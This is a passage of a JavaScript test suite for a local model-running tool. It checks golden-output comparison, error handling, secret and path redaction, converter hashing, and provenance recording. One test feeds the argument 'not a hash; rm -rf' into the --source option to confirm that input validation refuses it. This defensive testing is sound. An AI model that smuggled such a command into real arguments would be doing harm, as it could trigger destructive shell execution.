  assert.ok(!written.includes(f.d) && !/buriti-models-home/.test(written), "no local path in the result");
  assert.ok(/NOT a speed claim/.test(written));
});

test("teeth: a token flipped at position 20 is 'diverges late', at 3 'diverges early', in one prompt only is found and located", async () => {
  const f = fakeSetup();
  fs.mkdirSync(f.gold);
  await R.runModel(base(f, { record: true }));
  const late = await R.runModel(base(f, { env: { FAKE_FLIP_AT: "20" } }));
  assert.strictEqual(late.comparison.verdict, "diverges late");
  assert.strictEqual(late.comparison.first_divergence, 20);
  assert.strictEqual(late.status, "ok", "a mismatch is not a failure of the run");
  const early = await R.runModel(base(f, { env: { FAKE_FLIP_AT: "3" } }));
  assert.strictEqual(early.comparison.verdict, "diverges early");
  const one = await R.runModel(base(f, { env: { FAKE_FLIP_AT: "5", FAKE_FLIP_PROMPT: "Fibonacci" } }));
  assert.strictEqual(one.comparison.prompts_same, 2);
  assert.strictEqual(one.comparison.prompts.find((p) => p.first_divergence === 5).prompt_id, "code");
  const other = fakeSetup();
  fs.mkdirSync(other.gold);
  const ng = await R.runModel(base(f, { goldenDir: other.gold }));
  assert.strictEqual(ng.comparison.verdict, "no golden", "a file whose SHA-256 has no golden says so");
});

test("teeth: an engine that never gets ready, a reply without logprobs and a missing file are errors with a reason, not a pass", async () => {
  const f = fakeSetup();
  fs.mkdirSync(f.gold);
  const a = await R.runModel(base(f, { env: { FAKE_NEVER_READY: "1" } }));
  assert.strictEqual(a.status, "error");
  assert.match(a.error, /not ready/);
  assert.ok(!a.error.includes(f.d), "the temporary folder is redacted from the message");
  const b = await R.runModel(base(f, { env: { FAKE_NO_LOGPROBS: "1" } }));
  assert.strictEqual(b.status, "error");
  assert.match(b.error, /no logprobs/);
  const c = await R.runModel(base(f, { file: path.join(f.d, "absent.gguf") }));
  assert.strictEqual(c.status, "error");
  assert.match(c.error, /does not exist/);
  const r = await R.runModel(base(f, { record: true, env: { FAKE_NO_LOGPROBS: "1" } }));
  assert.ok(!fs.readdirSync(f.gold).some((x) => x.startsWith("golden-")), "a failed run never writes a golden");
  assert.strictEqual(r.status, "error");
});

test("teeth: the API key in an answer is redacted from the written result", async () => {
  const f = fakeSetup();
  fs.mkdirSync(f.gold);
  const r = await R.runModel(base(f, { env: { FAKE_LEAK: "1" } }));
  const text = fs.readFileSync(path.join(f.out, "tiny.json"), "utf8");
  assert.ok(!/buriti-[0-9a-f]{32}/.test(text), "no API key in the result");
  assert.ok(text.includes("<redacted>"));
  assert.strictEqual(r.status, "ok");
});

test("the converter driver hashes each output, deletes it, compares with the recorded hashes and shows a difference", async () => {
  const f = fakeSetup();
  fs.mkdirSync(f.gold);
  const folder = path.join(f.d, "qwen3-0.6b-bf16");
  fs.mkdirSync(folder);
  const rec = await R.convertRun({ exe: process.execPath, args: [f.script], folder, types: "F16,Q8_0", out: f.out, goldenDir: f.gold, record: true, pollMs: 20 });
  assert.strictEqual(rec.status, "ok", rec.error);
  const g = JSON.parse(fs.readFileSync(path.join(f.gold, "convert-golden.json"), "utf8"));
  assert.strictEqual(g.outputs.length, 2);
  assert.strictEqual(g.outputs[0].sha256, crypto.createHash("sha256").update("GGUFF16").digest("hex"));
  const same = await R.convertRun({ exe: process.execPath, args: [f.script], folder, types: "F16,Q8_0", out: f.out, goldenDir: f.gold, pollMs: 20 });
  assert.ok(same.outputs.every((o) => o.equal === true), JSON.stringify(same.outputs));
  const diff = await R.convertRun({ exe: process.execPath, args: [f.script], folder, types: "F16,Q8_0", out: f.out, goldenDir: f.gold, pollMs: 20, env: { FAKE_CONVERT_SALT: "1" } });
  assert.ok(diff.outputs.every((o) => o.equal === false), "a different output is reported as different");
  const none = await R.convertRun({ exe: process.execPath, args: [f.script], folder, types: "F16", out: f.out, goldenDir: path.join(f.d, "nogold"), pollMs: 20 });
  assert.strictEqual(none.outputs[0].windows_sha256, null, "no recorded hash: 'not recorded'");
  const written = fs.readFileSync(path.join(f.out, "convert.json"), "utf8");
  assert.ok(!written.includes(f.d), "no local path");
});

test("the converter driver keeps ONLY the types asked for the quantization-error test and deletes the others", async () => {
  const f = fakeSetup();
  fs.mkdirSync(f.gold);
  const folder = path.join(f.d, "qwen3-0.6b-bf16");
  fs.mkdirSync(folder);
  const keepDir = path.join(f.d, "kept");
  const r = await R.convertRun({ exe: process.execPath, args: [f.script], folder, types: "F16,Q8_0,Q4_K_M", keep: "F16,Q4_K_M", keepDir, out: f.out, goldenDir: f.gold, pollMs: 20 });
  assert.strictEqual(r.status, "ok", r.error);
  assert.deepStrictEqual(fs.readdirSync(keepDir).sort(), ["F16.gguf", "Q4_K_M.gguf"], "only the two asked types are kept");
  assert.strictEqual(fs.readFileSync(path.join(keepDir, "F16.gguf"), "utf8"), "GGUFF16", "the kept file is the converted output, byte for byte");
  assert.strictEqual(r.outputs.filter((o) => o.kept_for_quant_error).length, 2);
  assert.ok(!r.outputs.find((o) => o.type === "Q8_0").kept_for_quant_error, "Q8_0 was not asked: it is deleted");
  const none = await R.convertRun({ exe: process.execPath, args: [f.script], folder, types: "F16", out: f.out, goldenDir: f.gold, pollMs: 20 });
  assert.ok(!none.outputs[0].kept_for_quant_error, "without --keep nothing is kept (the disk guard of the old behaviour)");
});

// ---------------------------------------------------------------- D223 item 4: --how, --how-file, --source and the provenance fields of a recorded golden
async function recordTiny(extra = {}) {
  const f = fakeSetup();
  fs.mkdirSync(f.gold);
  const r = await R.runModel(base(f, { record: true, date: "2026-12-10", ...extra }));
  const gname = fs.readdirSync(f.gold).find((x) => x.startsWith("golden-tiny-"));
  const raw = gname ? fs.readFileSync(path.join(f.gold, gname), "utf8") : "";
  return { f, r, raw, g: raw ? JSON.parse(raw) : null };
}
const withEnv = async (vars, fn) => {
  const old = {};
  for (const k of Object.keys(vars)) { old[k] = process.env[k]; process.env[k] = vars[k]; }
  try { return await fn(); } finally { for (const k of Object.keys(vars)) { if (old[k] === undefined) delete process.env[k]; else process.env[k] = old[k]; } }
};

test("--how is stored verbatim in recorded.how and the provenance fields are written", async () => {
  const how = "Windows 10, i7-7500U, build 1234abc with \"quotes\", no BURITI_* variable; recorded twice, byte-identical";
  const { f, g, raw } = await recordTiny({ how, source: "ABCDEF0123456789", argv: ["run", "--bin", "/opt/x/buriti.exe", "--file", "/opt/m/tiny.gguf", "--label", "tiny", "--how", how, "--record"] });
  assert.strictEqual(g.recorded.how, how);
  assert.strictEqual(g.recorded.source, "abcdef0123456789");
  assert.strictEqual(g.recorded.executable_sha256, crypto.createHash("sha256").update(fs.readFileSync(process.execPath)).digest("hex"));
  assert.strictEqual(g.recorded.executable_bytes, fs.statSync(process.execPath).size);
  assert.deepStrictEqual([g.recorded.host.node, g.recorded.host.os, g.recorded.host.arch], [process.version, process.platform, process.arch]);
  assert.strictEqual(g.recorded.model_sha256_argument, f.sha);
  assert.strictEqual(g.model.file, "tiny.gguf");
  assert.match(g.recorded.command, /^node tools\/models-run\.js run --bin <bin> --file <file> --label tiny --how <how> --record$/);
  assert.ok(!raw.includes(f.d) && !raw.includes("/opt/x") && !raw.includes("/opt/m"), "no local path in the golden");
  assert.deepStrictEqual(M.checkProvenance("g.json", g.recorded), []);
});

test("--how-file is read verbatim (the final line break removed) and conflicts with --how", async () => {
  const d = tmp("cm-how-");
  const hf = path.join(d, "how.txt");
  fs.writeFileSync(hf, "line one\nline two  with  spaces\n");
  const { g } = await recordTiny({ howFile: hf, source: "abc1234" });
  assert.strictEqual(g.recorded.how, "line one\nline two  with  spaces");
  const f = fakeSetup();
  fs.mkdirSync(f.gold);
  const r = await R.runModel(base(f, { record: true, how: "a", howFile: hf, source: "abc1234" }));
  assert.strictEqual(r.status, "error");
  assert.match(r.error, /--how or --how-file, not both/);
  assert.strictEqual(fs.readdirSync(f.gold).length, 0, "nothing recorded");
});

test("a missing --source warns (a note and stderr) but still records, with source null; a bad --source is refused", async () => {
  const { g, r } = await recordTiny();
  assert.strictEqual(r.status, "ok");
  assert.strictEqual(g.recorded.source, null);
  assert.ok(r.notes.some((n) => /WARNING: no --source/.test(n)));
  const bad = await recordTiny({ source: "not a hash; rm -rf" });
  assert.strictEqual(bad.r.status, "error");
  assert.match(bad.r.error, /--source must be/);
  assert.strictEqual(bad.g, null);
});

test("buriti_env lists the BURITI_* variables set in the process; path-like values are not written", async () => {
  await withEnv({ BURITI_ROPE_F64: "1", BURITI_ENGINE: "/opt/secret/llama-server" }, async () => {
    const { g, raw } = await recordTiny({ source: "abc1234" });
    assert.strictEqual(g.recorded.buriti_env.BURITI_ROPE_F64, "1");
    assert.strictEqual(g.recorded.buriti_env.BURITI_ENGINE, "<set, value not recorded>");
    assert.ok(!raw.includes("secret"));
  });
  const none = await recordTiny({ source: "abc1234" });
  assert.ok(!("BURITI_ROPE_F64" in none.g.recorded.buriti_env));
  assert.deepStrictEqual(R.buritiEnv({ BURITI_NO_REPACK: "1", OTHER: "x" }, "no_repack"), { BURITI_NO_REPACK: "1" });
});

test("old goldens (no provenance fields) stay valid; a malformed new field is reported", () => {
  assert.deepStrictEqual(M.checkProvenance("old.json", { date: "2026-12-04", how: "x" }), []);
  assert.deepStrictEqual(M.checkProvenance("old.json", undefined), []);
  assert.strictEqual(M.checkProvenance("n.json", { source: "zz" }).length, 1);
  assert.strictEqual(M.checkProvenance("n.json", { executable_sha256: "abc" }).length, 1);
  assert.strictEqual(M.checkProvenance("n.json", { buriti_env: { HOME: "1" } }).length, 1);
  assert.strictEqual(M.checkProvenance("n.json", { host: { node: "v1" } }).length, 1);
  assert.deepStrictEqual(M.checkAll(root).problems, [], "every golden of the repository passes the checker");
});
test("compareRun records where the golden was recorded, and the markdown line says so (D468)", () => {
  const g = { ...golden(seq(24)), recorded: { platform: "win32/x64", date: "2026-12-21" } };
  const c = M.compareRun(g, run(seq(24)));
  assert.strictEqual(c.golden_platform, "win32/x64");
  assert.strictEqual(c.golden_date, "2026-12-21");
  const none = M.compareRun(golden(seq(24)), run(seq(24)));
  assert.strictEqual(none.golden_platform, null, "an old golden without provenance gives null, not a guess");
  assert.strictEqual(none.golden_date, null);
});
